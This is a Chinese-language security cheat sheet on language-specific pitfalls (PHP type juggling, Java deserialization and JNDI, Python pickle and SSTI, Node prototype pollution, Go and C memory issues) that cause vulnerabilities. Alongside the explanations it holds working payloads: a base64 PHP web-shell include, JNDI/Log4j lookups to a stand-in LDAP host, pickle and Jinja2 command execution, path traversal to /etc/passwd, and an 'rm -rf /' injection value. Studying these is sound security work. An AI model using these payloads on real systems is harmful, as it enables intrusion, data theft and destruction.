# 语言隐式行为陷阱

> AI 训练数据中稀缺的语言/框架特定行为。
> 这些不是"漏洞类型"，是导致漏洞的**语言机制**。

## PHP

### 弱类型比较（最高频 0-day 根因）

```php
// == 松散比较的灾难
"0e123456" == "0e654321"  // true! 都被解释为科学计数法 0
"1abc" == 1                // true! 字符串转数字取前缀
null == ""                 // true
null == "0"                // false (这个反直觉)
"0" == false               // true
[] == false                // true
"php" == 0                 // true! (PHP < 8.0)

// in_array 松散模式
in_array("1admin", [1, 2, 3])  // true! "1admin" 被转为 1
in_array("0e123", ["0e456"])   // true!

// strpos 返回值陷阱
if (strpos($haystack, $needle))  // 位置 0 时返回 0，被当成 false!
// 必须用: if (strpos($haystack, $needle) !== false)

// md5/sha1 比较
md5($a) == md5($b)  // 如果两个哈希都是 0e 开头 → 科学计数法相等
// 必须用: hash_equals(md5($a), md5($b))

// switch 的松散比较
switch ($input) {
    case 0:  // "any_string" 也会匹配! (PHP < 8.0)
}
```

### 类型杂耍绕过认证
```php
// 密码比较绕过
if ($input == $stored_hash)  // 如果 stored_hash 是 "0e..." 格式
    // 攻击者发送 "0" 或 "0e000000" 即可绕过

// JSON 反序列化类型注入
$data = json_decode($input, true);
if ($data['admin'] === true)  // 安全
if ($data['admin'] == true)   // "1", 1, [1], {"x":1} 都通过

// preg_replace /e 修饰符 (PHP < 7.0)
preg_replace('/pattern/e', $replacement, $subject)  // replacement 被 eval
```

### 文件系统陷阱
```php
// include 的远程包含
include($user_input);  // php://filter/convert.base64-encode/resource=config
                       // phar://upload/avatar.jpg (反序列化触发!)
                       // data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+

// phar:// 反序列化（不需要 unserialize 调用）
file_get_contents("phar://upload/avatar.jpg");  // 触发 __destruct
is_file("phar://upload/avatar.jpg");            // 也触发!
file_exists("phar://...");                      // 也触发!

// 空字节截断 (PHP < 5.3.4)
include($_GET['page'] . ".php");  // page=../../etc/passwd%00 → 截断 .php
```

## Java

### 反射/类加载链
```java
// Spring 参数绑定 → ClassLoader 链 (Spring4Shell 根因)
// JDK 9+ 的 Module 系统打开了新路径:
obj.getClass().getModule().getClassLoader()...  // 可达 Tomcat AccessLogValve

// 注解处理器的隐式执行
@DataScope  // AOP 切面中的 SQL 拼接，开发者可能不知道参数可控
// 追踪: Controller → @DataScope → AOP 切面 → SQL ${} 替换

// MyBatis ${} vs #{}
${param}  // 直接字符串替换 → SQL 注入
#{param}  // PreparedStatement 参数化 → 安全
// 但: ORDER BY ${field} 无法用 #{} → 必须白名单
```

### 反序列化 Gadget 思维
```java
// 不是找 readObject，是找"哪些类的 readObject/finalize 有危险操作"
// 关键: 入口类 → 中间类(链式调用) → 终点类(执行命令/写文件/SSRF)

// 常见入口: ObjectInputStream.readObject(), XMLDecoder, XStream, Fastjson, Jackson
// Fastjson AutoType: {"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://x/a"}
// 1.2.47 缓存绕过: 先加载 Class 对象到缓存，再引用
```

### JNDI 注入（不只是 Log4j）
```java
// 任何 lookup 调用都可能是 JNDI 注入
InitialContext.lookup(userInput)  // 直接
// 间接: 数据源配置、JMX、RMI 注册表
// 绕过: ${${lower:j}ndi:ldap://x/a}  // Log4j 嵌套表达式
```

## Python

### Pickle/反序列化
```python
# 任何 pickle.loads 都是 RCE（如果输入可控）
class Evil:
    def __reduce__(self):
        return (os.system, ('id',))
pickle.loads(user_input)  # 执行 __reduce__

# yaml.load 不带 Loader
yaml.load(user_input)  # 等价于 yaml.unsafe_load
# !!python/object/apply:os.system ['id']

# shelve 底层是 pickle
shelve.open(user_controlled_path)  # 危险
```

### 模板注入 (SSTI)
```python
# Jinja2: 如果模板字符串本身可控
render_template_string(user_input)  # SSTI
# {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
# {{''.__class__.__mro__[1].__subclasses__()}}  # 遍历所有子类找 os._wrap_close

# 检测: 用户输入是否进入 Template() 构造而非 render() 参数
```

### 路径/命令
```python
# os.path.join 的陷阱
os.path.join("/safe/base", user_input)
# 如果 user_input = "/etc/passwd" → 结果是 /etc/passwd (绝对路径覆盖!)

# subprocess shell=True
subprocess.call("ls " + user_input, shell=True)  # 命令注入
# 即使 shell=False，如果参数列表可控也有风险
```

## JavaScript/Node.js

### 原型链污染
```javascript
// 如果 merge/assign 递归合并用户输入
function merge(target, source) {
    for (let key in source) {
        if (typeof source[key] === 'object') merge(target[key], source[key]);
        else target[key] = source[key];
    }
}
// 攻击: {"__proto__": {"isAdmin": true}}
// 之后所有对象都有 isAdmin=true

// 检测: 递归合并函数 + 用户可控 JSON 输入
// 影响: 修改全局行为、绕过权限检查、修改模板引擎配置
```

### 类型混淆
```javascript
// == 的灾难 (同 PHP)
[] == false    // true
"" == false    // true
null == undefined  // true
"0" == false   // true

// JSON.parse 的 __proto__
JSON.parse('{"__proto__": {"polluted": true}}')
// 如果结果被 merge 到对象 → 污染
```

### Node.js 特定
```javascript
// child_process 参数注入
exec("convert " + filename)  // filename = "x; rm -rf /"
// 即使 execFile 也有风险如果参数可控

// path.join 不防穿越
path.join("/base", "../etc/passwd")  // → /etc/passwd
// 必须: path.resolve + startsWith 检查

// require 动态加载
require(userInput)  // 如果可控 → 任意模块加载
```

## Go

### 类型断言 panic
```go
// interface{} 类型断言失败 → panic → DoS
val := data["key"].(string)  // 如果不是 string → panic
// 必须用: val, ok := data["key"].(string)

// JSON 反序列化到 interface{} → 数字全是 float64
var data map[string]interface{}
json.Unmarshal(input, &data)
data["id"].(int)  // panic! 实际是 float64
```

### 并发陷阱
```go
// map 并发读写 → panic (不是数据竞争，是直接 crash)
go func() { m[key] = val }()  // 并发写
go func() { _ = m[key] }()    // 并发读 → fatal error

// goroutine 泄漏 → 资源耗尽
// channel 未关闭、context 未取消 → goroutine 永远阻塞
```

### 路径处理
```go
// filepath.Join 不防穿越
filepath.Join("/base", userInput)  // userInput="../etc" → /etc
// 必须: filepath.Clean + strings.HasPrefix 检查

// filepath.Clean 的边界
filepath.Clean("/base/../etc")  // → /etc (穿越成功)
```

## C/C++

### 整数溢出
```c
// 大小计算溢出 → 堆溢出
size_t total = width * height * 4;  // 如果 width*height 溢出 → 分配过小
char *buf = malloc(total);          // 小 buffer
memcpy(buf, src, real_size);        // 溢出!

// 有符号/无符号比较
int len = -1;
if (len < MAX_SIZE)  // true! 但如果是 size_t 比较 → 巨大正数
    memcpy(dst, src, len);  // 灾难
```

### 格式化字符串
```c
printf(user_input);  // 经典，但现代代码中藏在:
syslog(LOG_INFO, user_input);
snprintf(buf, size, user_input);  // 第三个参数是格式串!
// %n 写入 → 任意地址写
```

### Use-After-Free 模式
```c
// 回调中的悬挂指针
register_callback(obj, handler);
free(obj);  // obj 被释放
// 稍后 handler 被调用时 obj 已无效

// 容器迭代中的失效
for (auto it = vec.begin(); it != vec.end(); ++it) {
    vec.erase(it);  // 迭代器失效!
}
```

## 通用框架陷阱

### ORM 不等于安全
```
MyBatis ${} 直接替换 (vs #{} 参数化)
Django .extra(where=[...]) / .raw(...) 绕过 ORM
Sequelize literal() / where() 中的原始 SQL
Laravel whereRaw() / orderByRaw() / DB::raw()
SQLAlchemy text() / .execute(raw_string)
```

### 认证中间件顺序
```
如果认证中间件在路由匹配之后执行 → 某些路由可能绕过
如果 CORS 中间件在认证之前 → preflight 可能泄露信息
如果错误处理在认证之前 → 异常可能绕过鉴权
```

### 配置覆盖链
```
环境变量 > 配置文件 > 默认值
如果环境变量可被低权限用户设置 → 覆盖安全配置
Spring: application.yml 中的 spring.datasource.url 可被 POST 参数覆盖?
Laravel: .env 中的 APP_DEBUG=true 在生产环境 → 信息泄露
```
